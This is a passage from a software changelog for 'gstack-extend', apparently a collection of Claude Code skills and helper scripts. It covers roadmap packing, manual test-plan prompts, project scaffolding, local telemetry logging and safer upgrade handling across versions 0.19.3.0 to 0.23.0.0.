- **Colliding tracks without an edge warn.** STYLE_LINT `unordered collision A ∥ B` when two tracks share a file and neither `_blocked-by` the other. Declare the edge or accept arbitrary order.

### Fixed

- Task titles with italics, trailing `_Source:` after `(S)`, and compound tags like `(S-M)` no longer drop silently. Done-marker bullets (`✓`) are not weighted. Family-ID splits (`101C` → `101C.1`) show up in the regen rename table even when titles diverge.

## [0.23.0.0] - 2026-08-14

### Added

- **`/roadmap` packing is a program.** Draft Tracks, then `bin/roadmap-pack` assigns Groups. Theme is a name, not a partition. Unrelated disjoint work lands in one launch batch; same-file work cannot sit in one Group. The audit's new `PACKING` section fails when written Groups disagree with the packer.
- **Session-weight sizing.** A Track is one PR / one session. Tag tasks `(S)` / `(M)` / `(L)` — S=1, M=2, L=4, XL=split. Cap is weight 4, not 300 invented lines. Deletes need `~N lines (del)` (title verbs are not enough). Markdown-only Tracks skip the code file-fanout cap.
- **Track card fence for `/autoplan`.** `/roadmap` writes `_out:`, `_read-first:`, `_produces:`, and `_blocked-by:` on each card so a planning session sees the user's stated scope without changing `/autoplan`.
- **`docs/roadmap-shipped.md`.** Optional shipped-history file. The audit merges it for frozen IDs; regen loads an ID+title index, not the essays.
- **`bin/roadmap-touches drift --track <id>`.** Hard-fails if committed, staged, unstaged, or untracked paths are not covered by `_touches:`.

### Changed

- Unspecified `_Depends on:_` is **none**, not "previous Group." Serial is opt-in. First regen after upgrade: run `bin/roadmap-pack --materialize` and write any implicit edges you still want.
- Default `parallelism_cap` is 6 (was 4). That is the launch-time throttle — do not sequence Groups just to cap WIP.
- You no longer compute the collision matrix by hand. `/roadmap` Step 2 runs `bin/roadmap-pack` and writes the bins it prints.
- Collision-split packer bins are serial (later layer + `_Depends on:`). Capacity overflow stays a ready sibling. A leftover singleton tail is absorbed into the previous bin when it fits under the hard max of 8.
- Live `Hotfix:` Groups jump the in-flight queue: non-hotfix Groups wait until they ship.
- `_touches: path (new)` is a legal token. Mixed `_blocked-by: Track 15A, 16B` keeps both IDs; `15a` canonicalizes to `15A`; unknown IDs fail STRUCTURE.
- Untagged write-tasks fail SIZE (they are not weight 0). Archive ID collisions warn instead of silently dropping the shipped copy.

## [0.22.3.0] - 2026-08-12

### Added

- **Native multi-host skill install.** `./setup --host auto` detects Claude, Codex, and OpenCode and installs each skill as its own `SKILL.md` directory. Codex goes to `~/.codex/skills/<name>/`, OpenCode to `~/.config/opencode/skills/<name>/`. The package checkout is never linked as a skill. `--quiet` and `--uninstall --host …` work per host. After upgrade, `update-run` re-runs `setup --host auto --quiet`.

## [0.22.2.0] - 2026-08-05

### Fixed: `/pair-review` asks fewer questions, and each one is answerable without thinking

Two complaints, both about the same thing: sessions took longer than they should. This release attacks both halves.

**Fixed: items that one glance covers are now one item.** The plan generator was splitting properties that sit next to each other on the same screen into separate items, then asking about each one. Worse, the existing `Covers:` smart-batching feature was absorbing exactly that case and "solving" it with a bundle prompt — still two items, still an extra question. And Step 3's "each group has 3-7 items" read as a quota, pressuring splits to fill it.

- **New Step 3.2 (Merge co-observable items)**, running *before* coverage inference so it claims those pairs first. Two items become one when a single action puts both properties on screen at the same moment **and** the human needs to do nothing additional — no navigation, click, scroll, or panel — to judge the second after the first.
- **The merge/`Covers:` boundary is now explicit in both directions.** Merge when both properties are judged in the same glance; `Covers:` only when one is *implied* by another but confirming it directly would take separate inspection (a cookie, a log line, a DB row). Emitting a `Covers:` link between two items visible on the same screen is now named as a missed merge, because it costs an extra bundle prompt to resolve what should have been one question.
- **The 3-7 quota is now a ceiling, not a target**, with "never invent items to hit a count." Merged items carry several pass conditions under one action; how many is judged by whether a FAIL would still be unambiguous, not counted.

**Fixed: the question you're asked is now just the question.** Items were arriving wrapped in background — what changed, why it matters, which file moved — burying the actual instruction. Every item now has a mandatory three-line shape: an imperative action line, a `PASS:` line, and a `FAIL:` line. `PASS` and `FAIL` describe what the eye sees, never intent ("inline red text reads 'Incorrect password'", not "error handling works"). `FAIL` names the specific wrong behavior rather than negating `PASS`, so you know what to watch for. Background moves to a `Context:` field that is written to disk and **never rendered in a prompt**; ask why and you get an answer in a separate message. If a one-line observable `PASS` can't be written, the item isn't a manual test — it's either already automated or underspecified.

All six item-render sites follow the shape (single item, batch, retest-after-fix, coverage bundle, plan review, report). Batch mode renders action + `PASS` only, deliberately, to keep three items scannable.

**Added: items are ordered for one walk through the app.** New Step 3.4 orders by state locality first (consecutive items share a screen — every state change between items is dead time), risk as the tiebreak (sessions get abandoned; the important verification should already be done), and destructive items last (they invalidate the setup for everything after, which beats the early signal). Groups follow the same logic one level up.

**Changed: `/test-plan` inherits the same contract.** It skips `/pair-review`'s Phase 1 entirely, so it now owns Steps 3, 3.2, and 3.4 itself. Extraction from review docs is the worst offender for redundant, prose-heavy items.

Resuming a session started before this release renders those items heading-only rather than emitting empty `PASS:`/`FAIL:` labels. 34 drift-locks added, including a catch-all proving no render site still uses the old opaque item token. Full suite green (1178 pass).

## [0.22.1.0] - 2026-06-09

### Changed: `/roadmap` detects shipped work git-first; three skills marked beta

**Fixed: `/roadmap` was reconstructing shipped state from the roadmap itself.** Step 1 (Gather) and Step 2 ("What is shipped?") derived "what's done" by walking `ROADMAP.md`'s `## Shipped` section and re-verifying each entry against scattered git history — the slow path that burned the context window cycling "is this one done yet?" before the regeneration could even start. The skill now establishes shipped ground truth *first*, from the always-present source:

- **New `### 1a. Establish shipped ground truth FIRST`** — read git commits as the real source of truth for what merged and what was completed last (`git log`, plus `git tag` / `git describe` for the latest release). `CHANGELOG.md` / `PROGRESS.md` are optional corroboration when present and skipped silently when absent (not every repo has them); when a doc and the commits disagree, the commits win.
- **Step 1b reads `ROADMAP.md` next**, purely as the cross-reference target — mapping the git-derived truth onto Track/Group IDs and surfacing what's still open. The explicit guard against re-verifying `## Shipped` entries against git stays in place; ground truth wins over stale roadmap state.
- **Step 2's "What is shipped?"** now reconciles `## Shipped` against the git-derived ground truth instead of treating the roadmap as the source: frozen IDs are trusted, but anything shown shipped in the ground truth while still parked in `## Current Plan` / `## In Progress` is promoted, and discrepancies are surfaced in the proposal.

**Changed: `/gstack-extend-init`, `/test-plan`, and `/review-apparatus` marked beta.** Each carries a `⚠️ Beta skill` banner after its frontmatter (instructing the agent to tell the user it's beta and that output warrants closer review), a `Beta (less battle-tested)` lead in its `description:`, a `Beta` status in the README skill table (`/review-apparatus` was "Stable", the other two "New"), and a `_(beta)_` tag on its CLAUDE.md routing line. No behavior change to those three skills — just honest signposting that they're newer and less proven.

Frontmatter and `SHARED:` protocol locks unaffected; full suite green (1153 pass).

## [0.22.0.2] - 2026-05-22

### Fixed: Group 14 — green `bun run test` baseline restored (drift-proof real-ROADMAP test)

`bun run test` now passes clean on `origin/main`. The `parsers-roadmap.test.ts` "real-world" block asserted hard-coded lifecycle states for specific Groups (`g6.isComplete === false`, `t7a.isComplete === false`) that were correct only while those Groups sat in `## Current Plan`. Groups 6 and 7 shipped and migrated into `## Shipped`, so the parser correctly resolved them to `shipped` — but the test still expected the old answers and failed. `/ship` had been skipping the suite on every run as a result.

**Root cause:** a test reading the *living* `docs/ROADMAP.md` and asserting on specific Group/Track numbers that move every release. The parser was never wrong; the assertions rotted. A `/plan-ceo-review` plus a Codex outside-voice pass caught that the failure undercounted (two stale assertions, not one) and that a naive repoint would have re-broken on a fully-drained roadmap.

**Fixed:** dropped the two volatile assertions; kept only the frozen `## Shipped` anchors (Groups 1 and 5, which never drift); and added a synthetic `state-section enclosure` fixture that proves `## Shipped` → complete and `## Current Plan` → not-complete deterministically, off the live document. Lifecycle behavior is now covered by controlled markdown instead of by reading a file that changes every ship. Test-only change; the parser is untouched.

## [0.22.0.1] - 2026-05-22

### Changed: roadmap regeneration — dropped `/claude-md-cleanup`, drained the inbox, shipped Group 12

A `/plan-ceo-review` of the planned `/claude-md-cleanup` skill (Track 14A) found that the official `claude-md-improver` plugin already covers the core need, so the Track was cut rather than built — a parallel gstack-extend skill would have been net-negative maintenance for marginal value-add. This release records that decision and the `/roadmap` regeneration that followed.

**Removed:** Group 14 (`/claude-md-cleanup`) and every reference to it, including the now-dangling `Depends on: Group 14` edge in Group 17.

**Changed: `docs/ROADMAP.md` regenerated.** Group 12 (`gstack-extend init`, shipped v0.21.0.0) moved from Current Plan into Shipped, slotted in version order between Groups 11 and 13. The two inbox items were drained: the pre-existing P1 `parsers-roadmap.test.ts` Group 6 completeness failure became the new Group 14 (listed first, since it unblocks the green test baseline), and the Track 12A `/review` polish bundle became Group 22. Collision-driven dependencies (Group 21 lands after both Group 20 and Group 22) plus WIP-lane sequencing keep the parallel front at the cap of 4. `bin/roadmap-audit` passes clean.

**Changed: `docs/PROGRESS.md`** — corrected the stale Groups 8→12 chain (it claimed `/claude-md-cleanup` shipped in 11A) to reflect what actually shipped: Groups 8–13, v0.19.1.0 → v0.22.0.0.

**Drained: `docs/TODOS.md`** — `## Unprocessed` inbox is now empty; both items were placed into the roadmap.

Docs-only change. One pre-existing test failure remains (`parsers-roadmap.test.ts:484`, Group 6 staleness) — unrelated to this diff and tracked as the new Group 14.

## [0.22.0.0] - 2026-05-16

### Added: Telemetry parity with gstack (Track 13A)

Until this version, gstack-extend skills emitted nothing. A cross-machine retro tool flying over a project saw every gstack skill activation (with duration, outcome, repo, source) and was blind to all gstack-extend activity — the five extend skills (`/full-review`, `/pair-review`, `/review-apparatus`, `/test-plan`, `/roadmap`) could run hundreds of times across a week and the activity log would show zero entries for them.

This Track closes that gap. Every extend skill activation now writes two JSON lines to `~/.gstack/analytics/skill-usage.jsonl` — a start line on entry and a full-record end line on completion — marked with both an `extend:<skill>` name prefix AND a `source:gstack-extend` field. The pair lands in the same sink as gstack's own events, so existing readers (cross-machine retro tooling, `/retro`, future cross-tool analytics) pick up extend activity with zero downstream code changes.

**Added: `bin/gstack-extend-telemetry`** — a ~30 LOC wrapper around gstack's existing `gstack-telemetry-log`. It prepends `--source gstack-extend` to every invocation, passes the rest through, and exits 0 silently when `gstack-telemetry-log` isn't on PATH or in the canonical install location. The 3-tier lookup (PATH → `$GSTACK_DIR/bin` → `$HOME/.claude/skills/gstack/bin`) means it works whether the user has gstack symlinked into PATH or just installed at the default location. `set -uo pipefail` (no `-e`) guarantees telemetry never crashes a skill mid-flight. `setup` symlinks the wrapper into `~/.local/bin/` alongside `gstack-extend` via a shared `wire_bin()` helper, so the per-skill epilogue's `command -v gstack-extend-telemetry` lookup resolves cleanly on vendored installs and Conductor workspaces where the canonical `$HOME` fallback path doesn't hold.

**Added: per-skill preamble + epilogue blocks** — five extend skill files (`skills/{full-review,pair-review,review-apparatus,test-plan,roadmap}.md`) each gain two canonical bash blocks wrapped in `<!-- SHARED:telemetry-preamble -->` and `<!-- SHARED:telemetry-epilogue -->` markers. The preamble reads the telemetry tier via `gstack-config get telemetry` (silent fallback to `off` if missing) and writes the start line to `~/.gstack/analytics/skill-usage.jsonl`. The epilogue computes duration and calls the wrapper with `--skill extend:<name> --duration N --outcome X`. Session id is `$$-$(date +%s)-$RANDOM` so two skills in the same bash subshell within the same second can't collide. Only the `_GE_SKILL="extend:<name>"` line differs per skill; everything else is byte-identical across the cohort.

**Note: no pending-marker crash detection.** The Track 13A design considered writing `.pending-$SESSION_ID` markers for cross-session crash visibility, but the adversarial review caught a phantom-row class of bugs: when gstack's `gstack-telemetry-log` finalize loop sees an extend skill's still-in-flight marker (concurrent multi-session Claude Code, scripts running alongside CC), it would write a duplicate `outcome:unknown` row that conflicts with the extend epilogue's real `outcome:success` row. Crash detection across both ecosystems requires coordinated namespacing (`.pending-extend-*` plus a gstack-proper patch) and is deferred to a future cross-repo Track.

**Added: drift-lock tests** — `tests/skill-protocols.test.ts` now extracts the canonical preamble + epilogue blocks from `skills/full-review.md` and asserts each of the other 4 skill files contains the templated version with its own `extend:<skill>` name. Mirrors the Track 10A `SHARED:upgrade-flow` extraction pattern. Any future drift across the cohort fails the test with a "propagate canonical text" message.

**Added: integration + contract test coverage** — `tests/telemetry.test.ts` runs the wrapper through 4 unit scenarios (tier=community writes, tier=off skips, missing-gstack no-ops, --source prepending verified via PATH stub) plus 3 end-to-end scenarios that spawn bash subshells executing the preamble + epilogue snippets and assert the resulting jsonl state. `tests/telemetry-contract.test.ts` is opportunistic: when gstack is installed it runs the wrapper against the real `gstack-telemetry-log` and asserts all 6 flags we depend on (`--source`, `--skill`, `--duration`, `--outcome`, `--session-id`, `--event-type`) round-trip correctly to the jsonl schema; when gstack is absent it SKIPs with an explicit marker. Catches drift from a future gstack release that renames a flag and silently breaks our wrapper.

**Test isolation: `tests/helpers/telemetry-env.ts`** — every telemetry test sets `HOME=$tmpdir` and symlinks the real gstack install into `$tmpdir/.claude/skills/gstack/` so the wrapper resolves the real `gstack-telemetry-log` but writes go to `$tmpdir/.gstack/analytics/`. Without this, `bun test` would pollute the developer's real telemetry file with test fixtures forever, corrupting the very dataset cross-machine retro tooling reads. Three fixture modes (`real` / `stub` / `absent`) cover the wrapper's three lookup paths.

Net diff: +369 lines across the 5 skill files + the helper wrapper + the helper module + 3 test files (1153 pass / 1 unrelated pre-existing fail in `parsers-roadmap.test.ts`).

## [0.21.0.0] - 2026-05-16

### Added: `gstack-extend init <project>` — bootstrap any new project in one command (Track 12A)

gstack-extend gets its first project-lifecycle CLI surface. `gstack-extend init my-app` scaffolds the canonical layout (`CLAUDE.md`, `ROADMAP.md`, `TODOS.md`, `PROGRESS.md`, `CHANGELOG.md`, `VERSION`, `docs/{designs,archive}/`), registers the project in `~/.gstack-extend/projects.json`, runs the post-render audit, and prints a "next 30 minutes" checklist pointing the user at `/roadmap`, `/review-apparatus`, and `/full-review`. Per-language test-command detection seeds CLAUDE.md correctly for bun, cargo, go, and python projects. Slug is derived from `git config --get remote.origin.url` (owner-repo), with `basename` fallback when no remote is configured.

Three flags shape the matrix: `--dry-run` prints a diff-style preview without touching the filesystem; `--no-prompt` makes the CLI fail loudly instead of hanging on stdin (required for skill/headless invocation); `--migrate` backfills missing canonical files on a partially-onboarded project, leaving any user-edited file alone. The defensive-minimal scaffold (`mkdir docs/{,designs,archive}` plus refuse-on-canonical-file-collision) refuses to overwrite work; the matrix exits 1 with `--migrate` hints when the target dir already has CLAUDE.md/etc. and `--migrate` wasn't passed. On post-render audit failure, rendered files are left in place — the audit output and a `--migrate` retry hint are printed to stderr so the user can inspect and re-run.

`setup` gains two new behaviors: it symlinks `~/.local/bin/gstack-extend` to the repo's `bin/gstack-extend` (fail-soft with a PATH-tip if `~/.local/bin` is missing or a non-symlink file blocks the target), and it auto-self-registers the gstack-extend repo itself into `projects.json` on the first run after this lands. The self-register call is wrapped to never break install — failure prints a one-line diagnostic plus a retry command. Subcommand namespace reserved: `gstack-extend list / status / doctor / migrate` exist as named stubs printing "coming in a future Group" so the CLI surface is committed before downstream Tracks negotiate around it.

### Added: `/gstack-extend-init` skill

Conversational wrapper around `gstack-extend init` for Claude Code sessions. Drives the interactive flow: gather target path, run `--dry-run` to show the user what would happen, optionally override `--name`, confirm, execute. Surfaces D3.A audit-fail behavior verbatim and walks the user through `--migrate` retry. In headless contexts the skill falls through to `gstack-extend init <target> --no-prompt` directly.

### Added: `bin/lib/projects-registry.sh` — JSON registry with atomic writes

`~/.gstack-extend/projects.json` is the v1 registry: `slug`, `name`, `path`, `remote_url` (nullable), `base_branch`, `version_scheme` ("4-digit"), `created_at` (UTC ISO 8601). Eight registry primitives: `registry_path`, `registry_init`, `registry_validate`, `registry_upsert` (idempotent — re-running with same slug refreshes the entry), `registry_has_slug`, `registry_get`, `registry_list`. Writes go through `mktemp` for an unpredictable temp filename (no symlink-attack window) + atomic `mv` for crash-safety + `chmod 0644` after the rename + a `trap RETURN` to sweep the tmp file on SIGKILL between jq and mv. Last-write-wins on concurrent invocations across sibling Conductor workspaces — documented as accepted v1 behavior.

JSON over YAML because `jq` is on PATH and no `yq` is anywhere; bash+JSON via jq is a one-liner for every consumer, bash+YAML is either brittle hand-rolling or a hard yq dependency.

### Added: `_die_with_line()` ERR-trap helper

`bin/lib/install-safety.sh` gains a shared ERR-trap helper that prints `Error: <file>:<line> exited with code <N>` plus call stack to stderr. Existing bins adopt it incrementally as they're touched. The new `bin/gstack-extend` dispatcher shields controlled `cmd_init` non-zero returns from the trap via `cmd_init "$@" || exit $?` so partial-onboarded / invalid-name / unknown-flag UX messages don't get a stack trace tacked on.

### Tests

Five new test files (~90 tests, all green): `tests/init-bin.test.ts` exercises CLI dispatch, the flag matrix across empty/partial/onboarded directory states, and argument validation; `tests/init-registry.test.ts` exercises all eight registry primitives plus the atomic-write invariant across 25 sequential upserts; `tests/init-templates.test.ts` validates `{{var}}` substitution and per-language detect for bun/cargo/go/python; `tests/init-distribution.test.ts` validates POSIX-portable readlink across direct, two-hop, and relative-target symlink invocations (macOS BSD + Linux); `tests/setup-init-wire.test.ts` exercises the `~/.local/bin/` symlink wire, idempotence, foreign-symlink uninstall safety, fail-soft when `~/.local/bin` is missing, and self-registration including the dedup invariant. All registry-touching tests set both `GSTACK_EXTEND_STATE_DIR=$tmpdir/gx` and `GSTACK_STATE_ROOT=$tmpdir/g` to isolate from the developer's real registry.

`tests/helpers/touchfiles.ts` gains five `MANUAL_TOUCHFILES` entries so the diff-narrowed test runner picks up changes to bin/templates/registry. `tests/update.test.ts` REAL_SETUP_SKILLS list bumped to include `gstack-extend-init` (the synthetic fixture needed the new placeholder skill file for the install count to match).

### Design pipeline

`/plan-ceo-review` SELECTIVE EXPANSION (Tier 2 of 3 — Plus) with 1-round adversarial spec-review subagent caught 9 issues, all fixed inline (registry schema lock, projects.json concurrency story, --migrate flag vs reserved subcommand stub distinction, env var name correction, distribution discovery via setup symlink, self-registration timing, per-flag exit semantics, behavior matrix, GSTACK_EXTEND_STATE_DIR test isolation). `/plan-eng-review` decided 3 architectural taste calls: JSON over YAML for the registry, defensive-minimal Layout Scaffolding inline (mkdir + canonical-file refusal), inline lang-detect with `# EXTRACT:` marker comment. `/review` specialist sweep (testing/maintainability/security in parallel) + Claude adversarial subagent caught 26 issues; 9 auto-fixed inline (the ERR-trap noise, dead `OVERWRITE_OK_FOR_MIGRATE` code, template trailing-newline loss, symlink-loop guard, registry mktemp hardening, etc.); 12 polish items deferred to `docs/TODOS.md` for triage as a follow-up Group.

### Roadmap

Track 12A → shipped. Sibling extraction work (originally Track 12B, "extract Layout Scaffolding into shared helper") promoted to its own Group 21 because intra-Group dependencies are banned by `/roadmap`'s `STRUCTURE` audit — the helper extraction depends on 12A and would collide on `bin/gstack-extend` otherwise. README gains a quickstart section.

Pre-existing test failure remains: `tests/parsers-roadmap.test.ts:484` (Group 6 staleness — Groups 6+7 shipped since the test was last touched). Confirmed unrelated to this branch via `git stash` test on clean HEAD before /ship. Filed for follow-up.

## [0.20.1.0] - 2026-05-16

### Added: `/pair-review` smart batching — coverage hints + post-PASS auto-bundle

Manual testing sessions just got materially less repetitive. When you generate a test plan in `/pair-review`, the agent now infers optional `Covers: [N, M]` links between items: if signing in covers items 3 (session cookie set) and 4 (logged-in nav renders), those links surface at plan-review time so you can vet them before any testing starts. Then in Phase 2, when you pass item 1, instead of clicking through items 3 and 4 individually, you see one bundled prompt: "Item 1 passed. Items 3, 4 are flagged as verified by your action. All pass, mark individually, or park a bug?" A 5-item plan resolves in 2-3 prompts instead of 5; on tightly coupled groups the throughput delta is 2-3x. The trust posture is calibrated: "verified by action" means your action plausibly demonstrated the property — when the property requires direct inspection (logs, cookies, DB state), the bundle prompt tells you to mark individually and verify each. Same posture as the existing BATCH mode, which already accepts "All pass" across three items.

Integrity isn't a casualty of efficiency. A new `PASSED_BY_COVERAGE` status sits alongside `PASSED` so the FAIL handler can distinguish bundled confirmations from direct evidence. When a covering item later fails — on ANY FAIL path, not just Fix Now — the items it backed get pulled back to `UNTESTED` for re-verification. Directly-`PASSED` items never demote (they have independent evidence and stay passed). Multi-cover provenance is tracked: if item 5 is covered by both items 1 and 2, item 5 only demotes when BOTH 1 and 2 are non-passed. Transitive coverage is explicitly NOT supported in v1 — bundles consider only direct edges in the just-passed item's `Covers:` list, no chained inference.

The plan-review experience is built around user control. After the existing test-plan approval prompt, a second prompt surfaces the coverage graph: "Coverage shortcuts the plan suggests: Item 1 → covers 3, 4. Bundling these saves ~4 prompts. Approve, edit, or strip all?" If the agent's guesses look wrong, you can drop edges one at a time, add new ones (with cycle/self-reference/existence validation), or strip the whole graph in one click — that reverts the session to today's per-item behavior. Three consecutive invalid edits trigger a bail-out prompt so the loop can't trap you. The Add Item flow in Phase 2 gets a covers picker too: new items can declare what they verify before being appended.

The infrastructure scales: BATCH mode keeps index-ordered selection (no leapfrogging — that would break checkpoints), but adds in-batch cluster hints + a post-batch walk that fires bundle prompts for out-of-batch covers in item order. Phase 3 resume re-validates the persisted covers graph and demotes orphaned `PASSED_BY_COVERAGE` items if their covering item was removed externally between sessions. Phase 3 dashboard renders a COVERAGE sub-block when any bundles exist. Phase 4 report adds "Coverage savings: K items confirmed by coverage across B bundles (saved K prompts)" so you can see how much the feature actually saved per session — and a "Bundles accepted: B/O" line surfaces the inference acceptance rate as calibration data (sub-50% means heuristics need tuning).

Design pipeline: this feature went through `/plan-ceo-review` SELECTIVE EXPANSION mode (5 cherry-picks all accepted, 3-iteration spec review 5→7→9/10), `/codex review` outside-voice (13 critiques, 5 patched inline including the multi-cover provenance rule and the demotion-on-all-FAIL-paths fix), and `/plan-eng-review` (5 findings, all patched — including a "prose-as-code adaptation" pattern for the markdown skill: helper functions become named-reference patterns (`terminal-passed statuses`), cache invalidation becomes load-bearing imperative sentences with grep invariants). 27 new test invariants in `tests/skill-protocols.test.ts` lock the prompt-options table (5 sites with exact strings), the trust-posture language, the load-bearing E3 re-read sentence, the multi-cover demotion rule, the transitive-coverage non-support note, and the BATCH out-of-batch walk language. 4 new tests in `tests/parsers-pair-review-session.test.ts` lock forward-compat with `PASSED_BY_COVERAGE` and backward-compat with pre-coverage group files.

Pre-existing test failure: `tests/parsers-roadmap.test.ts:484` asserts Group 6 is "active" (uncompleted), but ROADMAP.md now lists Groups 6-11 as shipped. The assertion's premise rotted as the roadmap advanced past it. Unrelated to smart-batching; fix in a separate PR. Not blocking.

## [0.20.0.1] - 2026-05-14

### Changed: regenerated roadmap to absorb v0.19/v0.20 drift, archived v2 state-model spec

`docs/ROADMAP.md` was 4 ships behind reality — Group 6 sat in `## In Progress` with all four tracks already shipped, two `/pair-review` shipments (`v0.19.0.1` cross-branch resume hotfix, `v0.19.1.0` concurrent sessions feature) had never been recorded at all, and Tracks 7A/8A/10A had landed as `v0.19.2.0`/`v0.19.3.0`/`v0.20.0.0` without ever moving to `## Shipped`. `/roadmap` regenerated the entire upcoming plan from scratch per the v2 doctrine, preserved the existing Shipped tail, and added five new shipped Groups (6 closure + retroactive 7 and 8 for the un-roadmapped `/pair-review` work + 9, 10, 11 for the post-roadmap ships). Inbox drained from 4 items to empty: 1 item (`[plan-eng-review:track=6A,defer=true]` drift test for skill section names) folded into the canonical-fragments Track because both touch `tests/skill-protocols.test.ts`; 3 items the user explicitly promoted to Current Plan rather than deferring — Group 18 (`migrations runner parity for gstack-extend upgrades`, ~30 LOC mirroring gstack's `gstack-upgrade/SKILL.md` Step 4.75), Group 19 (tighten the `DOC_LOCATION` "docs/ directory absent" gate to a stronger gstack-extend signal so generic Claude Code repos stop tripping it), and Group 20 (realpath preflight in the Layout Scaffolding skill prose so malicious-repo `docs/` symlinks can't trick the scaffolder into `mv`'ing files out of the worktree). Current Plan now spans Groups 12–20 with 12 tracks; Future grew to 11 entries.

ID renumbering was substantial — Group 7 (Tighten `git commit` failure handling) re-IDed to Group 9 in Shipped, Group 8 (Layout Scaffolding) → Group 10, Group 10 (`/gstack-extend-upgrade`) → Group 11, and the entire Current Plan slid forward to accommodate the retroactive 7 and 8 plus the three promoted Groups. The renames table is captured in the regeneration commit body for users re-anchoring on old IDs.

### Changed: archived `docs/designs/roadmap-v2-state-model.md`

The v2 state-section model design doc was tagged as an `ARCHIVE_CANDIDATES` audit fail (referenced `v0.18.14`; current `VERSION` is now `v0.20.0.1` and the model is fully shipped through `v0.19.0.0` plus 4 follow-on iterations). Moved to `docs/archive/` via `git mv` (preserves history). Both prose cross-references in `skills/roadmap.md` (frontmatter `description:` + the `## Spec` body line) updated to the new path. One stale code reference remains at `src/audit/checks/state-sections.ts:74` (the `MIGRATION_NEEDED` error string still points at the old `docs/designs/` path); `/roadmap`'s `HARD GATE: Documentation changes only` blocked the TS source update in this run, so it's tracked as a Future entry that the next code-touching Track will absorb in passing.

### Fixed: STRUCTURE, TODO_FORMAT, and FUTURE audit blockers

Three audit failures resolved by the regen, not by direct fix: STRUCTURE flagged Track 6D missing the `_N tasks . effort . risk . files_` metadata line (auto-resolves when 6D moved to Shipped, which uses bullet form not Track form); TODO_FORMAT flagged 4 inbox tags using the legacy kebab grammar (`[review:track-8a]`) instead of canonical `key=value` (`[review:track=8A]`) — auto-resolves when the inbox drains to empty; FUTURE flagged a stray `---` separator that the regen had inserted between the last Future bullet and `## Shipped`. ARCHIVE_CANDIDATES cleared by the move described above. Post-apply audit: every check passes, including SIZE, COLLISIONS, GROUP_DEPS (20 groups validated), and PARALLELISM_BUDGET. No code, config, or CI files touched — pure docs.

## [0.20.0.0] - 2026-05-14

### Added: `/gstack-extend-upgrade` skill (Track 10A)

A first-class upgrade path for gstack-extend, mirroring gstack's own `/gstack-upgrade`. Run `/gstack-extend-upgrade` to check for and install updates on demand — no more `git pull` archaeology. The standalone command does a forced update check and, when invoked with nothing to upgrade, disambiguates *why*: "up to date", "checks disabled", or "couldn't reach GitHub" are now distinct, honest messages instead of a single vague "no update".

### Changed: consolidated the upgrade flow into one canonical block

The upgrade flow used to be inlined — and silently divergent — across all 5 skill preambles (`pair-review`, `roadmap`, `full-review`, `review-apparatus`, `test-plan`). `roadmap`'s copy had a broken recovery command (it told you to `git pull` but forgot to re-run `setup`), an ASCII arrow where the others used unicode, and a truncated handler. Track 10A collapses all of that into a single `SHARED:upgrade-flow` verbatim block, sourced from `skills/gstack-extend-upgrade.md` and embedded byte-identically in all 6 files. `tests/skill-protocols.test.ts` now drift-locks the block across every file and pins the load-bearing behavior strings, so the copies can never diverge again. The interactive "Yes, upgrade now" path now branches on `bin/update-run`'s actual result instead of unconditionally reporting success, and "Always keep me up to date" only arms auto-upgrade after a *confirmed* successful run.

### Fixed: `bin/update-run` no longer reports false success or loses stashed work

`bin/update-run` runs under `set -e`; a failure in a git stage (fetch, checkout, setup) used to exit without emitting any result line, leaving callers unable to tell success from failure. It now has an EXIT trap that guarantees exactly one `UPGRADE_OK` / `UPGRADE_FAILED` line, names the failed stage, and — critically — restores the user's branch and pops their stash before reporting, so a failed upgrade never strands them on `main` with work stashed away. A shared `restore_stash` helper adds two data-safety guards: it only pops the stash when the worktree is back on the branch the stash came from (no more applying branch-local work onto `main`), and it clears the stash flag on success so a later failure can't pop a *second* time and silently drop an unrelated stash entry. The preamble bootstrap also gained a guard so a failed `readlink` can no longer resolve `_EXTEND_ROOT` to `.` and execute a script from the caller's working directory.

### Added: preamble bootstrap empty-guard + `setup` registration

Every skill preamble now guards `_SKILL_SRC` non-empty before deriving `_EXTEND_ROOT`. `gstack-extend-upgrade` is registered in `setup`'s `SKILLS` array so it installs alongside the other skills; `tests/update.test.ts` and the audit-compliance suite were updated for the 6-skill count.

## [0.19.3.0] - 2026-05-12

### Added: Layout Scaffolding skill section + audit gap fixes (Track 8A)

Closes the CEO-reviewed deferral from Track 5A. `/roadmap` now auto-offers to scaffold a project's `docs/` layout (`docs/`, `docs/designs/`, `docs/archive/`) and execute the audit's `Suggested: git mv` lines in one batch confirm when the audit reports misplaced docs or no `docs/` directory on a CLAUDE.md-onboarded project. The whole flow is skill-prose-only — no new binary subcommand, no parallel JSON channel — because `doc-type.ts` already shipped pre-quoted shell-safe suggestions and `/roadmap` already orchestrates user prompts via AskUserQuestion.

**New skill section** in `skills/roadmap.md`: "Layout Scaffolding" describes trigger detection (DOC_LOCATION non-pass OR DOC_TYPE_MISMATCH non-pass with `git mv` lines OR new `docs/ directory absent` finding), batch plan presentation with blocked-items surfaced informationally, and the per-mv execution flow. Preflight: `git rev-parse --is-inside-work-tree` distinguishes not-in-git from in-git-but-untracked so the executor picks `mv` vs `git mv` per-file via `git ls-files --error-unmatch --`. All scaffold directories validated before any moves; partial failures HALT with a summary listing completed/failed/not-attempted; no rollback (idempotent re-run handles recovery). Plain-`mv` branch has explicit `[ -e "<dst>" ]` collision precheck — `git mv` refuses to overwrite by default, but plain `mv` is silently destructive (codex catch on two design docs with same basename collapsing to one destination).

**Audit fixes** consumed by the new flow: `src/audit/checks/doc-location.ts` emits a new `docs/ directory absent` finding when `docs/` is missing AND no project doc lives at root AND CLAUDE.md is present at root or `docs/` — the CLAUDE.md gate is load-bearing (without it the finding fires on every bare repo `roadmap-audit` happens to touch, dirtying ~27 of 28 snapshot fixtures; with it, only the new `docs-dir-absent-with-claude` fixture exercises the case). The check also gains `Suggested: git mv` lines on every existing root-misplacement and docs-misplacement finding so the Layout Scaffolding move list can actually act on them — pre-Track-8A, DOC_LOCATION emitted descriptive findings only and the move list would have been empty for the most common case (TODOS.md/ROADMAP.md/PROGRESS.md in root). `taxonomy.ts` both-exist findings now name the precedence reality ("X.md exists in BOTH root and docs/ — root copy is used; docs/ copy is invisible to the audit. Reconcile manually.") so users who hit the collision case know which copy is canonical without re-reading `cli.ts:findDoc`. The DOC_LOCATION both-exist branch is deliberately NOT duplicated — TAXONOMY already owns that signal.

